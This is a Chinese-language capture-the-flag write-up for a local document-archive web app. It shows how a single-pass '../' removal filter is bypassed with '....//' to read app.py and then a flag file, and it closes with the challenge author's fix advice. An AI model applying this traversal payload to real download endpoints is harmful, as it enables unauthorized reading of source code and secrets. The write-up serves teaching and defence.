# WP · Acme 档案中心（路径穿越 + 源码审计）

## 0. 信息收集

打开 `http://127.0.0.1:5000`，首页三个公开档案，下载链接是：

```
/download?file=public/readme.txt
```

看首页源码：

```html
<!-- 下载接口是老代码：os.path.join(ROOT, file)，只在前面 replace 了一下 ../，别动它 -->
<!-- 新档案不用加白名单，公开目录就够了 -->
```

这两句注释已经把实现方式交出来了：`os.path.join` + 单次 `replace("../","")`。
顺手看一眼 `robots.txt`：

```
Disallow: /data
# 别抓数据目录，里面只有运维配置
```

`/data` 直接访问是 403，但 `/download?file=data/meta.json` 能读到运维配置
（里面那个 `admin_token` 是假的，提示"flag 文件名写在服务端代码里"）。

## 1. 确认过滤行为

请求 `?file=../app.py`，返回 404，页面上写着：

```
请求：../app.py
清洗后：app.py
服务端解析为：instance/app.py
```

`../` 被删掉了，路径还留在 `instance/` 里面 —— 典型的「单次删除」过滤。

## 2. 绕过：`....//`

`'....//'.replace('../','')` 的结果是 `'../'`：

```
....//        ->  按字符看：  .  .  .  .  /  /
位置 2 起是 "../"（第 3、4 个字符是点，第 5 个是斜杠）
删掉这一段     ->  残留  .  .  /   =  "../"
```

也就是说，只要让 `../` 出现在串中间，删掉一轮之后前后拼起来又成了 `../`。
请求：

```
/download?file=....//app.py
```

服务端清洗后得到 `../app.py`，`os.path.join(ROOT, "../app.py")` 再 `normpath`，
就跳出了 `instance/`，落到项目根目录，读到 `app.py` 全文。

## 3. 从源码拿 flag 文件名

读回来的 `app.py` 里写死了：

```python
FLAG_FILE = "data/flag_9f8a3c1d.txt"
```

文件名是随机后缀，猜不到 —— 这就是为什么必须先读源码。

## 4. 取 flag

```
/download?file=data/flag_9f8a3c1d.txt
```

```
flag{tr4v3rs4l_b34ts_n41v3_r3pl4c3}
```

## 5. 一键复现

```bash
python solve.py                    # 默认 http://127.0.0.1:5000
python solve.py http://target:5000
```

`solve.py` 打印的五个步骤就是上面 1-4 的机器版。

## 6. 修复建议（出题人视角）

| 错法 | 问题 |
| --- | --- |
| `path.replace("../","")` | 单次删除，`....//` 直接还原 |
| 只检查 `"../" in path` | 单次检查也挡不住 `....//`、URL 二次编码 |
| `os.path.join` 后不校验 | 拼接本身就允许跳出基准目录 |

正确做法二选一：

```python
# 方案 A：realpath 之后校验前缀
base = os.path.realpath(ROOT)
full = os.path.realpath(os.path.join(base, user_path))
if not full.startswith(base + os.sep):
    return 403

# 方案 B（更稳）：不接受任意路径，只接受 id
DOC_MAP = {"readme": "public/readme.txt", "contract": "public/2026-supply-contract.txt"}
rel = DOC_MAP.get(user_path)
```

## 7. 这道题想让你记住什么

- 「删敏感字符」永远不是过滤，**规范化再校验**才是；
- 报错页面会泄露服务端的真实处理过程，这是最好的信息源；
- 任意文件读取往往不是终点，读源码/配置 → 拿到下一步的凭证才是完整链路。
